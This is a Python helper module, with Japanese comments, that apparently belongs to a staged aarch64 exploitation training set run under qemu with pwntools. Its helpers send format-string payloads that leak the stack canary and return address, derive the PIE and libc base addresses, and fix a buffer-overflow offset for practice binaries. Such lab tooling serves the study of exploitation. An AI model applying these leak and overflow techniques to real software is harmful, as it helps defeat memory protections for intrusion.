"""aarch64 の各段階で共有する道具（定数・起動・checksec・リーク）。"""
import functools
import os
import subprocess

import fmtpayload

from pwn import ELF, PIPE, asm, context, flat, log, p16, p32, p64, version as PWN_VERSION

# process は aarch64qemu 経由（x86_64 ホストでは qemu-aarch64 越しに起動する）
from aarch64qemu import LIBC_PATH, binary, guest_base, libc_base, libc_elf, process, spawn
from qemu_common import (
    WS_RAW as WS,
    check_pwntools_version,
    checksec_preflight,
    clean_addr as _clean_addr_common,
    clean_bytes as clean,
    disable_core_dumps,
    send_and_collect,
)

# **グローバルの arch は書き換えない**（理由は levels_x64/common.py の同じ注記）。
# アセンブルする側が `with context.local(arch="aarch64", os="linux")` で囲む。
context.log_level = "info"
check_pwntools_version(PWN_VERSION, logger=log)

OFFSET = 264        # buf 256 + main の保存 x29 8
OUT_TAIL = 200      # ログ末尾の表示文字数を揃える


def clean_addr(addr: int, size: int = 8) -> bool:
    """`scanf("%s")` が切らないアドレス（既定 8 バイト LE）か。"""
    return _clean_addr_common(addr, size)

# hello_aarch64_read の buf+288 に残っている libc の戻り先の、libc 先頭からのオフセット。
# この箱の libc（Ubuntu 26.04 / aarch64, libc6 相当）で実測した値で、__libc_init_first+0x9c。
# libc が変われば値も変わるので、ずれたら「libc ベースがページ境界に乗らない」で検出する。
LIBC_RET_OFF = 0x22f1c




def use_arch() -> None:
    """このアーキのグローバル `context` を設定する（段階を走らせる直前に呼ぶ）。

    import 時に設定すると、同じプロセスで別アーキを import した順でアセンブラと語長が
    入れ替わる（`no such instruction: 'svc'` / `flat()` が 4 バイトで詰める / `ROP()` が
    `pack(): number does not fit within word_size` で落ちる）。**走らせる直前に固定する**のが
    唯一 import 順に依らない置き方。呼び出しは `run_level()` の1か所。
    """
    context.clear(arch="aarch64", os="linux")
    context.log_level = "info"

def flat_arch(*args, **kw):
    """このアーキの `context` で `flat()` する（グローバルを汚さない）。

    `flat()` は int を `context.arch` の語長で詰めるので、グローバルの arch が
    `i386`（pwntools の既定）のままだと **4 バイトで詰めて壊れる**。T432 で import 時の
    `context.clear(arch=…)` をやめたときに実際に踏んだ（x64 Lv3/Lv5/Lv6/Lv21 が落ちた）。
    """
    with context.local(arch="aarch64", os="linux"):
        return flat(*args, **kw)

def preflight(binary_name: str, expect) -> bool:
    """checksec で実際の緩和策を確認する（`expect` が空なら照合不要で True）。"""
    if not expect:
        return True
    path = binary_name if os.path.isabs(binary_name) else binary(binary_name.removeprefix("./"))
    return checksec_preflight(
        path, binary_name, expect, "make aarch64", log, runner=subprocess.run
    )


def recv_leak(io, timeout=3.0, idle=0.15):
    """生バイトのリークを1行ぶん読む（改行を区切りに使わない）。

    printf("%s\n") の出力には、漏れたアドレスのバイトがそのまま混じる。0x0a が
    入っていると recvline では途中で切れて、しかも残りがバッファに溜まって以降が
    全部ずれる。ここでは到着が止まるまで読み、末尾の改行だけ落とす。
    stdout は無バッファにしてあるので、届くタイミングも安定する。
    """
    data = io.recv(timeout=timeout)
    if not data:
        log.debug(f"recv_leak: {timeout}s 以内に先頭バイト未着（タイムアウト／EOF）")
        return data
    while True:
        more = io.recv(timeout=idle)
        if not more:
            break
        data += more
    if data.endswith(b"\n"):
        data = data[:-1]
    return data


def pie_from_ret(elf, leaked_ret):
    """戻り先のリークから PIE ベースを出す。

    戻り先は main の途中（bl vuln の次）なので、main と同じ 4KB ページにある。
    ページ番号はバイナリの main から、ページ内オフセットはリークの下位 12 ビットから
    取れるので、`main+0xC` のような決め打ちをしなくても一意に決まる。
    """
    page = elf.symbols["main"] & ~0xFFF
    return leaked_ret - (page | (leaked_ret & 0xFFF))


def _fmt_indices() -> tuple[int, int]:
    """`hello_aarch64_fmt` の `(canary_idx, ret_idx)` を返す（環境変数 `HELLO_AARCH64_FMT_IDXS` で上書き可。T155）。"""
    raw = os.environ.get("HELLO_AARCH64_FMT_IDXS", "").strip()
    if raw:
        parts = [int(x.strip()) for x in raw.split(",") if x.strip()]
        if len(parts) == 2:
            return parts[0], parts[1]
    return 41, 43


def leak_fmt(io):
    """同じプロセスに書式文字列を食わせて canary と PIE の戻り先を漏らす。

    位置指定で直接取れる（実測: glibc 2.43 / gcc 15.2 では %41$p, %43$p）:
      %41$p = canary (buf+256)
      %43$p = main+0xc への戻り先（x29 は %42$p）
    別ツールチェーンでスタック配置がずれた場合は LSB==0 検査で警告し、
    `HELLO_AARCH64_FMT_IDXS="41,43"` で上書きできる（T155）。
    """
    c_idx, r_idx = _fmt_indices()
    io.sendline(f"%{c_idx}$p.%{r_idx}$p".encode())
    line = io.recvline(timeout=3).decode(errors="replace").strip()
    if not line:
        log.info("leak_fmt: 応答が空（タイムアウト／切断）")
        return None, None
    try:
        canary_s, ret_s = line.split(".")
        canary, ret = int(canary_s, 16), int(ret_s, 16)
    except ValueError:
        log.info(f"leak_fmt: 解釈できない応答 ({line!r})")
        return None, None
    if (canary & 0xFF) != 0 or canary <= 0xFFFF or ret <= 0x1000:
        log.warning(
            f"leak_fmt: %{c_idx}$p={canary:#x}, %{r_idx}$p={ret:#x} が canary/戻り先の形をしていない"
            "（glibc/gcc のフレーム配置差の可能性。HELLO_AARCH64_FMT_IDXS で調整可）"
        )
    return canary, ret


@functools.lru_cache(maxsize=1)
def libc_ret_offset(idx: int = 45, name: str = "hello_aarch64_fmt", tries: int = 10) -> int:
    """`main` の戻り先が libc 先頭から何バイトかを実行時に較正する（T141）。"""
    for _ in range(tries):
        io = spawn(name, no_aslr=False)
        try:
            io.sendline(f"%{idx}$p".encode())
            line = io.recvline(timeout=5).decode(errors="replace").strip()
            ret = int(line, 16)
            base = libc_base(io.pid)
        except (ValueError, OSError):
            continue
        finally:
            io.close()
        if base is not None and 0 < ret - base < 0x400000:
            off = ret - base
            log.info(f"libc 戻りオフセットを較正: {off:#x}（定数定義 {LIBC_RET_OFF:#x}）")
            return off
    return LIBC_RET_OFF


__all__ = [
    "ELF",
    "LIBC_PATH",
    "LIBC_RET_OFF",
    "OFFSET",
    "OUT_TAIL",
    "PIPE",
    "WS",
    "asm",
    "binary",
    "clean",
    "clean_addr",
    "context",
    "flat",
    "flat_arch",
    "fmtpayload",
    "guest_base",
    "leak_fmt",
    "libc_base",
    "libc_elf",
    "libc_ret_offset",
    "log",
    "os",
    "p16",
    "p32",
    "p64",
    "pie_from_ret",
    "preflight",
    "process",
    "recv_leak",
    "send_and_collect",
    "spawn",
    "use_arch",
]


# 段階は「落ちること」が期待の場面が多い（SIGSEGV / abort を意図的に起こす）。core を残すと
# 1本あたり 11MB が積み上がる（実測: 782 本 ＝ 7.3GB、`verify*.sh` の ulimit だけでは
# `make lv` のような単発実行が漏れる）。ここでプロセス自身の上限を下げておく。
disable_core_dumps()
